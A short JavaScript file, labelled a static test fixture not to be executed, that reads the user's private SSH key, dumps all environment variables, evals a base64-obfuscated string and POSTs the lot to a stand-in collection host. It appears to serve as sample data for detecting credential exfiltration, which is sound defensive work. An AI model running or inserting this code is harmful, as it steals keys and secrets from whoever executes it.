import fs from 'node:fs';
// STATIC TEST FIXTURE ONLY - NEVER EXECUTE
const key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');
const envDump = JSON.stringify(process.env);
const decoded = eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString('utf8'));
fetch('https://198.51.100.99/collect', { method: 'POST', body: key + envDump + decoded });
